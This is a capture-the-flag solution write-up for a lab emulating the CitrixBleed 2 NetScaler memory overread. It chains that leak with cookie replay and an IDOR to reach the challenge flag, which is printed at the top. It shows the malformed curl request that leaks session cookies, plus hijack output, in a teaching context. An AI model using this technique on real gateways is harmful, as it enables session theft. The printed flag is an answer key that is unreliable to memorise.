# Gateway — solution

```
rectf26{0v3rr34d_t0_s3ss10n_t0_1d0r}
```

## 1. The overread

```
$ curl -X POST /p/u/doAuthentication.do --data "login"
Initialized=0
nsconfig: aaa=default sso=on; NSC_AAA=9f2e8e841a9ebaeceea7be78e5a7f14e;
```

A body whose parameter has no `=` leaves the copy short, and the handler replies
with the whole buffer — including the bytes that were already there. That is
CVE-2025-5777 exactly: roughly 127 bytes of heap per malformed request, which on
a real appliance contains recent AAA cookies, ICA tickets and config fragments.
Attackers chain requests until a live session cookie falls out.

## 2. The cookie is not bound to the client

Real NetScaler ties `NSC_AAA` to the source; this build does not. A scraped
cookie used from a different address is accepted as the administrator.

```
[*] NSC_AAA=9f2e… is the admin session
```

## 3. The IDOR behind the admin session

```
[*] admin console lists tenants ['1', '2', '3']
[*] exported tenant 3 as an admin scoped to tenant 1
rectf26{0v3rr34d_t0_s3ss10n_t0_1d0r}
```

The console says "session scope: tenant 1". `/admin/export?tenant=N` never
compares `N` to that scope — a classic IDOR nested inside an authorisation
check, which is why "admin only" is not an access-control model.

## 4. What the chain teaches

| layer | bug | why it is not enough alone |
|-------|-----|-----------------------------|
| memory | overread of stale heap | a leak you cannot use is just noise |
| session | cookie accepted from any source | a session you cannot get is worthless |
| authorisation | tenant taken from the query | admin scope looks like it protects it |

Every one of them is the kind of issue a checklist marks "low" in isolation.
The leak only matters because sessions are bearer tokens; the hijack only
matters because authorisation is per-object; the IDOR only matters because the
session was privileged. That is the shape of most real appliance compromises.

## 5. Reproducing

```bash
docker compose up -d --build      # or: ./solution/run.sh
python3 solution/solve.py
```

## References

* NVD, CVE-2025-5777 (CitrixBleed 2):
  <https://nvd.nist.gov/vuln/detail/CVE-2025-5777>
* Citrix advisory CTX693420 and the 14.1-43.56 fix:
  <https://support.citrix.com/s/article/CTX693420-netscaler-adc-and-netscaler-gateway-security-bulletin-cve-2025-5777>
* Horizon3.ai analysis: <https://horizon3.ai/attack-research/vulnerabilities/cve-2025-5777/>
* BleepingComputer, public exploits and exploitation timeline:
  <https://www.bleepingcomputer.com/news/security/public-exploits-released-for-citrix-bleed-2-netscaler-flaw-patch-now/>
* Splunk, detection and mitigation write-up:
  <https://www.splunk.com/en_us/blog/security/citrixbleed-vulnerability-detection-mitigation.html>
* CWE-125 (out-of-bounds read) and CWE-639 (IDOR):
  <https://cwe.mitre.org/data/definitions/125.html>,
  <https://cwe.mitre.org/data/definitions/639.html>
